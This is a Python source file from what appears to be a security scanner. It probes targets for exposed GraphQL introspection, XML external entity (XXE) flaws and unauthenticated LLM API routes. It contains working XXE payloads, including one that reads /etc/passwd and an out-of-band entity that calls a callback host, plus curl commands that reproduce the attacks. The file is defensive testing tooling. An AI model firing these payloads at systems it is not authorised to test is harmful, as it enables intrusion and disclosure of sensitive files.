"""
core/protocol_adapters.py
Target-Agnostic Protocol & Content-Type Specific Adapters.

Implements deep semantic handling for:
1. GraphQL Introspection & Schema Ingestion
2. XML / SOAP / XXE Structured Payloads
3. AI / LLM Route Probing & Tool Schema Auditing
"""

import json
import logging
import urllib.parse
import urllib.request
from typing import Any, Dict, List, Optional, Tuple

logger = logging.getLogger("ai_asset_discovery.core.protocol_adapters")


class GraphQLAdapter:
    """
    Detects GraphQL endpoints and executes standard introspection queries
    to discover hidden mutations, queries, and schema definitions.
    """

    INTROSPECTION_QUERY = {
        "query": """
        query IntrospectionQuery {
          __schema {
            queryType { name }
            mutationType { name }
            types {
              name
              kind
              fields {
                name
                description
              }
            }
          }
        }
        """
    }

    @classmethod
    def test_endpoint(
        cls,
        url: str,
        headers: Optional[Dict[str, str]] = None,
        timeout: float = 8.0,
    ) -> Tuple[Optional[Dict[str, Any]], List[str]]:
        """
        Sends GraphQL introspection request.
        Returns (finding_dict, discovered_operations_list).
        """
        req_headers = {
            "Content-Type": "application/json",
            "Accept": "application/json",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AIAssetDiscovery/1.0",
        }
        if headers:
            req_headers.update(headers)

        post_data = json.dumps(cls.INTROSPECTION_QUERY).encode("utf-8")
        try:
            req = urllib.request.Request(url, data=post_data, headers=req_headers, method="POST")
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                body_bytes = resp.read()
                try:
                    data = json.loads(body_bytes.decode("utf-8", errors="ignore"))
                except Exception:
                    return None, []

                schema = (data.get("data") or {}).get("__schema")
                if schema and isinstance(schema, dict):
                    types = schema.get("types") or []
                    ops = []
                    for t in types:
                        if isinstance(t, dict) and t.get("name") not in ("__Schema", "__Type", "__Field", "__InputValue"):
                            for f in (t.get("fields") or []):
                                if isinstance(f, dict) and f.get("name"):
                                    ops.append(f"{t.get('name')}.{f.get('name')}")

                    finding = {
                        "name": "OWASP A05: GraphQL Introspection Enabled & Schema Information Disclosure",
                        "template_id": "graphql-introspection-enabled",
                        "severity": "MEDIUM",
                        "matched_at": url,
                        "cve_ids": ["CWE-200"],
                        "description": "The GraphQL endpoint has introspection enabled, disclosing the entire schema, queries, mutations, and internal types.",
                        "raw": {
                            "template-id": "graphql-introspection-enabled",
                            "info": {
                                "name": "GraphQL Introspection Enabled",
                                "severity": "medium",
                                "classification": {"cwe-id": ["CWE-200"]},
                            },
                            "matched-at": url,
                            "curl-command": f"curl -s -X POST -H 'Content-Type: application/json' -d '{json.dumps(cls.INTROSPECTION_QUERY)}' {url}",
                            "response": f"Introspection enabled. Extracted {len(ops)} GraphQL operations/fields.",
                        },
                        "details": {
                            "operations_count": len(ops),
                            "sample_operations": ops[:10],
                        }
                    }
                    return finding, ops
        except Exception as e:
            logger.debug(f"[GraphQL Adapter] Non-fatal probe notice on {url}: {e}")

        return None, []


class XMLXXEAdapter:
    """
    Submits structured XML / SOAP payloads with external entity declarations
    to discover XXE and out-of-band XML parsing vulnerabilities.
    """

    @classmethod
    def test_endpoint(
        cls,
        url: str,
        oast_engine: Optional[Any] = None,
        headers: Optional[Dict[str, str]] = None,
        timeout: float = 8.0,
    ) -> List[Dict[str, Any]]:
        """
        Dispatches structured XML payloads to detect local file disclosure or out-of-band entity hits.
        """
        findings: List[Dict[str, Any]] = []

        req_headers = {
            "Content-Type": "application/xml",
            "Accept": "*/*",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AIAssetDiscovery/1.0",
        }
        if headers:
            req_headers.update(headers)

        # 1. Local file disclosure probe
        file_payload = (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<!DOCTYPE root [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>\n'
            '<root><data>&xxe;</data><name>&xxe;</name><test>&xxe;</test></root>'
        ).encode("utf-8")

        try:
            req = urllib.request.Request(url, data=file_payload, headers=req_headers, method="POST")
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                body = resp.read().decode("utf-8", errors="ignore")
                if "root:x:0:0" in body or "/bin/sh" in body or "/bin/bash" in body:
                    findings.append({
                        "name": "OWASP A05: XML External Entity (XXE) Local File Disclosure",
                        "template_id": "xxe-file-disclosure",
                        "severity": "HIGH",
                        "matched_at": url,
                        "cve_ids": ["CWE-611"],
                        "description": "Target parsed XML entity with file:// protocol and returned contents of /etc/passwd in response.",
                        "raw": {
                            "template-id": "xxe-file-disclosure",
                            "info": {"name": "XXE File Disclosure", "severity": "high", "classification": {"cwe-id": ["CWE-611"]}},
                            "matched-at": url,
                            "curl-command": f"curl -s -X POST -H 'Content-Type: application/xml' --data-binary @- {url} << 'EOF'\n{file_payload.decode('utf-8')}\nEOF",
                            "response": body[:400],
                        },
                        "details": {"verified": True, "extracted_file": "/etc/passwd"},
                    })
        except Exception as e:
            logger.debug(f"[XML Adapter] Local XXE notice on {url}: {e}")

        # 2. Out-of-band XML payload probe
        if oast_engine:
            try:
                nonce, oast_url = oast_engine.generate_token(url, "xml_body", "xxe")
                oob_payload = (
                    f'<?xml version="1.0" encoding="UTF-8"?>\n'
                    f'<!DOCTYPE root [ <!ENTITY % ext SYSTEM "{oast_url}"> %ext; ]>\n'
                    f'<root><data>&ext;</data></root>'
                ).encode("utf-8")
                req = urllib.request.Request(url, data=oob_payload, headers=req_headers, method="POST")
                with urllib.request.urlopen(req, timeout=timeout) as _:
                    pass
            except Exception as e:
                logger.debug(f"[XML Adapter] OOB XXE dispatch notice on {url}: {e}")

        return findings


class AILlmAdapter:
    """
    Inspects AI/LLM routes (/v1/chat/completions, /v1/models, /mcp/) for
    unauthenticated access, prompt exposure, or sensitive gateway metadata.
    """

    BASELINE_COMPLETION = {
        "model": "gpt-3.5-turbo",
        "messages": [{"role": "user", "content": "ping"}],
        "max_tokens": 5,
    }

    @classmethod
    def test_endpoint(
        cls,
        url: str,
        headers: Optional[Dict[str, str]] = None,
        timeout: float = 6.0,
    ) -> List[Dict[str, Any]]:
        findings: List[Dict[str, Any]] = []

        req_headers = {
            "Content-Type": "application/json",
            "Accept": "application/json",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AIAssetDiscovery/1.0",
        }
        if headers:
            req_headers.update(headers)

        is_models = "/models" in url.lower()
        is_chat = "chat/completions" in url.lower() or "completions" in url.lower()

        try:
            if is_models:
                req = urllib.request.Request(url, headers=req_headers, method="GET")
            elif is_chat:
                post_data = json.dumps(cls.BASELINE_COMPLETION).encode("utf-8")
                req = urllib.request.Request(url, data=post_data, headers=req_headers, method="POST")
            else:
                req = urllib.request.Request(url, headers=req_headers, method="GET")

            with urllib.request.urlopen(req, timeout=timeout) as resp:
                status = resp.status
                body = resp.read().decode("utf-8", errors="ignore")
                
                # Check for 200 OK with valid model or completion data
                if status == 200 and any(k in body for k in ('"object": "list"', '"choices":', '"model":', '"tools":')):
                    findings.append({
                        "name": "OWASP LLM01: Unauthenticated AI/LLM API Route Exposure",
                        "template_id": "ai-route-unauthenticated-exposure",
                        "severity": "HIGH",
                        "matched_at": url,
                        "cve_ids": ["CWE-306"],
                        "description": "AI Gateway / LLM completion or model endpoint is publicly accessible without authentication.",
                        "raw": {
                            "template-id": "ai-route-unauthenticated-exposure",
                            "info": {"name": "Unauthenticated AI Route", "severity": "high", "classification": {"cwe-id": ["CWE-306"]}},
                            "matched-at": url,
                            "curl-command": f"curl -s -X {'GET' if is_models else 'POST'} {url}",
                            "response": body[:300],
                        },
                        "details": {"status_code": status, "response_sample": body[:300]},
                    })
        except Exception as e:
            logger.debug(f"[AI Adapter] Non-fatal probe notice on {url}: {e}")

        return findings
